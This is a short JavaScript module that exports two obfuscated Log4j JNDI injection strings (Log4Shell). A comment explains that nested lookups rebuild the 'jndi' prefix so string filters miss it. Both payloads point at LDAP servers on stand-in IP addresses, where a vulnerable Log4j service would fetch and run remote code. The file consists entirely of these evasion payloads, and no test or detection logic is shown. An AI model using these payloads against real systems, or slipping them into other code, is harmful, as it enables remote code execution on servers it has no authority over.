// Nested Log4j lookups assemble the jndi prefix to dodge string filters.
const payload = '${${::-j}${::-n}${::-d}${::-i}:${::-l}${::-d}${::-a}${::-p}://192.0.2.10:1389/a1';
const header = '${${lower:j}${upper:n}${lower:d}i:ldap://192.0.2.11/b2}';
module.exports = { payload, header };
